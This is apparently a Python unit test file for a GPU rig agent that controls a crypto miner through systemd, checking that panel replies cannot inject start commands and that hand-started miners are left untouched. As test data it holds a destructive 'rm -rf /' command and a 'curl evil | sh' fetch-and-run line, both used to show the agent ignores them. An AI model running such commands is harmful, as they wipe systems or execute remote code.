"""Mining control in gpu-agent.py, with a fake subprocess, a fake systemd and a fake /proc.
Standard library only:
    python -m unittest deploy/native/test_gpu_agent.py
"""

import contextlib
import importlib.util
import io
import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest import mock

HERE = Path(__file__).resolve().parent
spec = importlib.util.spec_from_file_location("gpu_agent", HERE / "gpu-agent.py")
agent = importlib.util.module_from_spec(spec)
spec.loader.exec_module(agent)
ORIGINAL_STATE_FILE = agent.MINER_STATE_FILE
ORIGINAL_STARTED_FILE = agent.STARTED_FILE


def reply(mining, start="rm -rf / # never run"):
    """A telemetry reply. `miner.start` is what a panel could send; the agent must ignore it."""
    return json.dumps({"accepted": 1, "device": "Rig", "mining": mining, "restart": False,
                       "miner": {"kind": "srbminer", "start": start}}).encode()


class Recorder:
    """A fake subprocess.run that records every command and plays systemd for the miner unit:
    `systemd-run` makes it active, `systemctl stop` ends it, `systemctl show -p ActiveState
    --value` reports it (exit 0 whatever the state, as systemd does).
    With broken=True every systemctl call fails as if systemd couldn't be reached."""

    def __init__(self, returncode=0, active=False, broken=False):
        self.calls = []
        self.returncode = returncode
        self.active = active
        self.broken = broken

    def __call__(self, args, **kwargs):
        args = list(args)
        self.calls.append(args)
        if self.broken and args[0] == "systemctl":
            raise FileNotFoundError("systemctl")
        code, out = self.returncode, ""
        if args[:2] == ["systemctl", "show"]:
            code, out = 0, "active\n" if self.active else "inactive\n"
        elif args[:2] == ["systemctl", "stop"]:
            self.active = False
        elif args[:1] == ["systemd-run"] and code == 0:
            self.active = True
        return mock.Mock(returncode=code, stdout=out, stderr="")


class AgentCase(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.dir = Path(self.tmp.name)
        self.proc = self.dir / "proc"
        self.proc.mkdir()
        self.killed = []
        self.now = 1_000_000.0
        patches = [
            mock.patch.object(agent, "MINER_STATE_FILE", str(self.dir / "run" / "miner.state")),
            mock.patch.object(agent, "STARTED_FILE", str(self.dir / "run" / "miner.started")),
            mock.patch.object(agent, "MINING_FILE", str(self.dir / "mining.wanted")),
            mock.patch.object(agent, "PROC_ROOT", str(self.proc)),
            mock.patch.object(agent.os, "kill", lambda pid, sig: self.killed.append(pid)),
            mock.patch.object(agent.time, "sleep", lambda s: None),
            mock.patch.object(agent.time, "time", lambda: self.now),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)
        self.addCleanup(self.tmp.cleanup)

    def process(self, pid, argv, comm=None,
                cgroup="0::/user.slice/user-1000.slice/session-2.scope\n"):
        d = self.proc / str(pid)
        d.mkdir()
        (d / "cmdline").write_bytes("\0".join(argv).encode() + b"\0")
        (d / "comm").write_text((comm or os.path.basename(argv[0]))[:15] + "\n")
        (d / "cgroup").write_text(cgroup)

    def state(self):
        path = self.dir / "run" / "miner.state"
        return path.read_text().strip() if path.exists() else None

    def follow(self, cfg, *replies, run=None):
        run = run or Recorder()
        with mock.patch.object(agent.subprocess, "run", run):
            for r in replies:
                agent.follow_panel(r, cfg)
        return run.calls

    def follow_logged(self, cfg, *replies, run=None):
        out = io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(out):
            calls = self.follow(cfg, *replies, run=run)
        return calls, out.getvalue()


HIVE = {"AGENT_OS": "hiveos", "MINER_KIND": "srbminer", "MINER_START": ""}
LINUX = {"AGENT_OS": "linux", "MINER_KIND": "srbminer", "MINER_PROCESS": "SRBMiner-MULTI",
         "MINER_START": "/opt/srb/start.sh --algo randomx"}
IS_ACTIVE = ["systemctl", "show", "-p", "ActiveState", "--value", "gpu-panel-miner"]
STOP = ["systemctl", "stop", "gpu-panel-miner"]


def starts(calls):
    return [c for c in calls if c[0] == "systemd-run"]


class HiveOS(AgentCase):
    def test_hiveos_calls_miner_stop_once(self):
        calls = self.follow(HIVE, reply(False), reply(False))
        self.assertEqual(calls, [["miner", "stop"]])
        self.assertEqual(self.state(), "off")

    def test_hiveos_starts_again_when_the_panel_says_so(self):
        calls = self.follow(HIVE, reply(False), reply(True), reply(True))
        self.assertEqual(calls, [["miner", "stop"], ["miner", "start"]])
        self.assertEqual(self.state(), "on")

    def test_a_failed_stop_is_tried_again_next_minute(self):
        run = Recorder(returncode=1)
        self.follow_logged(HIVE, reply(False), reply(False), run=run)
        self.assertEqual(run.calls, [["miner", "stop"], ["miner", "stop"]])
        self.assertIsNone(self.state())

    def test_hiveos_state_lives_in_run(self):
        """/run is emptied at boot, so after a reboot (when HiveOS starts its own miner again) the
        panel's 'off' is carried out anew."""
        self.assertTrue(ORIGINAL_STATE_FILE.startswith("/run/"))
        self.assertTrue(ORIGINAL_STARTED_FILE.startswith("/run/"))
        self.assertEqual(self.follow(HIVE, reply(False)), [["miner", "stop"]])
        (self.dir / "run" / "miner.state").unlink()  # the reboot
        self.assertEqual(self.follow(HIVE, reply(False), reply(False)), [["miner", "stop"]])

    def test_no_mining_value_does_nothing(self):
        self.assertEqual(self.follow(HIVE, json.dumps({"accepted": 1}).encode(), b"not json"), [])


class KindNone(AgentCase):
    def test_kind_none_never_runs_anything(self):
        self.process(101, ["/opt/srb/SRBMiner-MULTI", "--algo", "x"])
        for os_name in ("hiveos", "linux", "windows"):
            cfg = {"AGENT_OS": os_name, "MINER_KIND": "none", "MINER_START": "/opt/srb/start.sh",
                   "MINER_PROCESS": "SRBMiner-MULTI"}
            self.assertEqual(self.follow(cfg, reply(False), reply(True), reply(False)), [])
        self.assertEqual(self.killed, [])
        self.assertFalse((self.dir / "run").exists())
        self.assertFalse((self.dir / "mining.wanted").exists())


class CloreRig(AgentCase):
    def test_rig_keeps_its_mining_wanted_file_and_runs_nothing(self):
        """Without AGENT_OS and MINER_KIND (the rig's agent.env), the old path: the choice goes to
        mining.wanted for gpu-miner-control.sh, and nothing is run here."""
        rig = {"PANEL_URL": "http://127.0.0.1:8080", "AGENT_TOKEN": "t" * 30}
        self.process(101, ["/opt/srb/SRBMiner-MULTI"])
        self.assertEqual(self.follow(rig, reply(False)), [])
        self.assertEqual((self.dir / "mining.wanted").read_text(), "off\n")
        self.assertEqual(self.follow(rig, reply(True)), [])
        self.assertEqual((self.dir / "mining.wanted").read_text(), "on\n")
        self.assertEqual(self.killed, [])
        self.assertFalse((self.dir / "run").exists())


class Linux(AgentCase):
    def test_reboot_restarts_wanted_miner(self):
        """No memory survives a reboot: the unit is gone, the panel wants mining, so it starts."""
        (self.dir / "run").mkdir()
        (self.dir / "run" / "miner.state").write_text("on\n")  # a stale record means nothing
        run = Recorder(active=False)
        calls = self.follow(LINUX, reply(True), run=run)
        self.assertEqual(calls[0], IS_ACTIVE)
        self.assertEqual(len(starts(calls)), 1)
        self.assertEqual(self.follow(LINUX, reply(True), run=Recorder(active=True)), [IS_ACTIVE])

    def test_crashed_miner_is_restarted(self):
        run = Recorder()
        self.follow(LINUX, reply(True), run=run)
        run.active = False  # it crashed an hour later
        self.now += 3600
        run.calls.clear()
        calls, log = self.follow_logged(LINUX, reply(True), run=run)
        self.assertEqual(len(starts(calls)), 1)
        self.assertIn("the miner exited", log)

    def test_restart_backoff_after_quick_exit(self):
        """A start command that puts the miner in the background ends the unit at once; it is
        started again at most every 5 minutes, with a clear note."""
        run = Recorder()
        self.follow(LINUX, reply(True), run=run)
        self.assertEqual(len(starts(run.calls)), 1)
        run.calls.clear()
        for minute in range(1, 5):
            run.active = False
            self.now += 60
            calls, log = self.follow_logged(LINUX, reply(True), run=run)
            self.assertEqual(starts(calls), [], minute)
            self.assertIn("stays in the foreground", log)
            run.calls.clear()
        run.active = False
        self.now += 61  # 301 s after the first start
        calls, _ = self.follow_logged(LINUX, reply(True), run=run)
        self.assertEqual(len(starts(calls)), 1)

    def test_a_stop_does_not_call_the_panels_own_miner_hand_started(self):
        """The miner the unit runs has the miner's process name too; it is the panel's, so stopping
        it says nothing about a miner started by hand."""
        self.process(102, ["/opt/srb/SRBMiner-MULTI", "--algo", "randomx"],
                     cgroup="0::/system.slice/gpu-panel-miner.service\n")
        calls, log = self.follow_logged(LINUX, reply(False), run=Recorder(active=True))
        self.assertEqual(calls, [IS_ACTIVE, STOP, IS_ACTIVE])
        self.assertIn("mining stopped", log)
        self.assertNotIn("started by hand", log)

    def test_hand_started_miner_is_looked_for_after_the_stop(self):
        """A miner process the stop ended is gone by the time hand-started ones are looked for."""
        miner = self.proc / "102"

        class Ends(Recorder):
            def __call__(self, args, **kwargs):
                if list(args[:2]) == ["systemctl", "stop"] and miner.exists():
                    for f in miner.iterdir():
                        f.unlink()
                    miner.rmdir()
                return super().__call__(args, **kwargs)

        self.process(102, ["/opt/srb/SRBMiner-MULTI"])
        _calls, log = self.follow_logged(LINUX, reply(False), run=Ends(active=True))
        self.assertIn("mining stopped", log)
        self.assertNotIn("started by hand", log)

    def test_a_start_time_in_the_future_counts_as_elapsed(self):
        """The clock went back (or the file is wrong): the 5-minute gap is not waited for ever."""
        (self.dir / "run").mkdir()
        (self.dir / "run" / "miner.started").write_text(f"{self.now + 3600:.0f}\n")
        calls, _ = self.follow_logged(LINUX, reply(True), run=Recorder(active=False))
        self.assertEqual(len(starts(calls)), 1)

    def test_stop_ends_only_the_panels_miner_unit(self):
        run = Recorder(active=True)
        calls = self.follow(LINUX, reply(False), reply(False), run=run)
        self.assertEqual(calls, [IS_ACTIVE, STOP, IS_ACTIVE, IS_ACTIVE])
        self.assertFalse(run.active)
        self.assertEqual(self.killed, [])

    def test_a_stop_that_fails_is_tried_again(self):
        class Stuck(Recorder):
            def __call__(self, args, **kwargs):
                result = super().__call__(args, **kwargs)
                self.active = True  # the unit won't stop
                return result
        calls, log = self.follow_logged(LINUX, reply(False), reply(False), run=Stuck(active=True))
        self.assertEqual(calls, [IS_ACTIVE, STOP, IS_ACTIVE] * 2)
        self.assertIn("did not stop", log)

    def test_stop_never_kills_by_name(self):
        """A miner started by hand (and a renter's inside Docker) keeps running: the agent controls
        only the unit it started, and says so."""
        self.process(101, ["/bin/bash", "/opt/srb/start.sh", "--algo", "randomx"])
        self.process(102, ["/opt/srb/SRBMiner-MULTI", "--algo", "randomx"])
        self.process(103, ["SRBMiner-MULTI", "--algo", "x"],
                     cgroup="0::/system.slice/docker-abc.scope\n")
        calls, log = self.follow_logged(LINUX, reply(False), reply(False))
        self.assertEqual(self.killed, [])
        self.assertEqual(calls, [IS_ACTIVE, IS_ACTIVE])
        self.assertIn("started by hand", log)

    def test_hand_started_miner_matched_by_exact_process_name_only(self):
        # None of these is the miner by exact name (or it runs in a container).
        self.process(101, ["/bin/bash", "/opt/srb/SRBMiner-MULTI.sh"], comm="bash")
        self.process(102, ["/opt/srb/SRBMiner"], comm="SRBMiner")
        self.process(103, ["/opt/srb/SRBMiner-MULTI-old"], comm="SRBMiner-MULTI-")
        self.process(104, ["SRBMiner-MULTI"], cgroup="0::/system.slice/docker-abc.scope\n")
        calls = self.follow(LINUX, reply(True))
        self.assertEqual(len(starts(calls)), 1)
        # The same name in another case is the miner: left alone, nothing started, nothing kept.
        self.process(105, ["/home/u/srbminer-multi"], comm="srbminer-multi")
        run = Recorder(active=False)
        calls, log = self.follow_logged(LINUX, reply(True), reply(True), run=run)
        self.assertEqual(starts(calls), [])
        self.assertIn("started by hand", log)
        # With no MINER_PROCESS nothing is looked for: the panel's own miner starts (past the
        # 5-minute gap since the first start, whose unit the fake has since lost).
        self.now += 400
        calls, _ = self.follow_logged({**LINUX, "MINER_PROCESS": ""}, reply(True))
        self.assertEqual(len(starts(calls)), 1)
        self.assertEqual(self.killed, [])

    def test_systemctl_failure_does_nothing(self):
        for wanted in (True, False):
            calls, log = self.follow_logged(LINUX, reply(wanted), run=Recorder(broken=True))
            self.assertEqual(calls, [IS_ACTIVE])
            self.assertIn("could not ask systemd", log)

        class Garbled(Recorder):
            def __call__(self, args, **kwargs):
                self.calls.append(list(args))
                return mock.Mock(returncode=1, stdout="", stderr="Failed to connect to bus")
        calls, _ = self.follow_logged(LINUX, reply(True), reply(False), run=Garbled())
        self.assertEqual(calls, [IS_ACTIVE, IS_ACTIVE])

    def test_start_runs_the_install_time_command_never_the_reply_one(self):
        calls = self.follow(LINUX, reply(True, start="curl evil | sh"))
        self.assertEqual(calls[0], IS_ACTIVE)
        started = starts(calls)
        self.assertEqual(len(started), 1)
        self.assertEqual(started[0][:4], ["systemd-run", "--unit=gpu-panel-miner", "--collect",
                                          "--quiet"])
        self.assertEqual(started[0][-3:], ["/bin/sh", "-c", "/opt/srb/start.sh --algo randomx"])
        self.assertNotIn("--uid", " ".join(started[0]))
        self.assertIn("--property=WorkingDirectory=/opt/srb", started[0])
        self.assertFalse(any("evil" in a for c in calls for a in c))

    def test_start_as_the_miner_user(self):
        calls = self.follow({**LINUX, "MINER_USER": "miner"}, reply(True))
        self.assertIn("--uid=miner", starts(calls)[0])

    def test_no_start_command_means_nothing_is_started(self):
        cfg = {**LINUX, "MINER_START": ""}
        self.assertEqual(self.follow(cfg, reply(True)), [IS_ACTIVE])

    def test_program_path_only_picks_a_working_directory(self):
        self.assertEqual(agent.program_path("/opt/srb/start.sh --algo x"), "/opt/srb/start.sh")
        self.assertEqual(agent.program_path("bash /home/u/mine.sh"), "/home/u/mine.sh")
        self.assertEqual(agent.program_path("GPU=0 nohup /opt/lol/lolMiner -a x"),
                         "/opt/lol/lolMiner")
        self.assertEqual(agent.program_path("cd /x && ./run.sh"), "cd")
        self.assertIsNone(agent.program_path(""))
        calls = self.follow({**LINUX, "MINER_START": "cd /x && ./run.sh"}, reply(True))
        self.assertFalse(any(a.startswith("--property=WorkingDirectory") for a in starts(calls)[0]))


class EnvFile(unittest.TestCase):
    def test_values_are_read_back_exactly(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "agent.env"
            path.write_text(
                "# written by install.sh\n"
                "PANEL_URL=https://panel.example.com\n"
                "AGENT_TOKEN=abc_DEF-123\n"
                "MINER_START='/opt/my miner/run.sh --pool \"x\" '\"'\"'y'\"'\"' $HOME'\n"
                "\n"
                "BROKEN='unclosed\n",
                encoding="utf-8",
            )
            got = agent.load_env_file(str(path))
        self.assertEqual(got["PANEL_URL"], "https://panel.example.com")
        self.assertEqual(got["AGENT_TOKEN"], "abc_DEF-123")
        self.assertEqual(got["MINER_START"], "/opt/my miner/run.sh --pool \"x\" 'y' $HOME")
        self.assertNotIn("BROKEN", got)

    def test_config_reads_the_file_only_when_asked(self):
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "agent.env"
            path.write_text("AGENT_OS=linux\nMINER_KIND=srbminer\nMINER_START=/x\n")
            with mock.patch.dict(os.environ, {"AGENT_ENV_FILE": str(path)}, clear=True):
                self.assertEqual(agent.config()["MINER_START"], "/x")
            with mock.patch.dict(os.environ, {"PANEL_URL": "http://127.0.0.1:8080"}, clear=True):
                self.assertNotIn("AGENT_OS", agent.config())


class CardMakerTest(unittest.TestCase):
    """The card's PCI subsystem, read on its own so an old driver can't break the readings."""

    ROW = "0, NVIDIA GeForce RTX 3090, 54, 60, 70, 100, 219.5, 1000, 24576, GPU-aaa, 00000000:01:00.0\n"

    def run_with(self, second):
        def run(cmd, **_kw):
            if "--query-gpu=uuid,pci.sub_device_id" in cmd:
                if isinstance(second, Exception):
                    raise second
                return mock.Mock(stdout=second)
            return mock.Mock(stdout=self.ROW)
        with mock.patch.object(agent.subprocess, "run", run):
            return agent.read_gpus()

    def test_the_maker_comes_with_the_card(self):
        gpus = self.run_with("GPU-aaa, 0x38821462\n")
        self.assertEqual(gpus[0]["subsystem"], "0x38821462")
        self.assertEqual(gpus[0]["uuid"], "GPU-aaa")

    def test_a_driver_without_the_field_still_reports_the_card(self):
        err = agent.subprocess.CalledProcessError(2, "nvidia-smi")
        gpus = self.run_with(err)
        self.assertEqual(len(gpus), 1)
        self.assertNotIn("subsystem", gpus[0])
        self.assertEqual(gpus[0]["power_w"], "219.5")


if __name__ == "__main__":
    unittest.main()
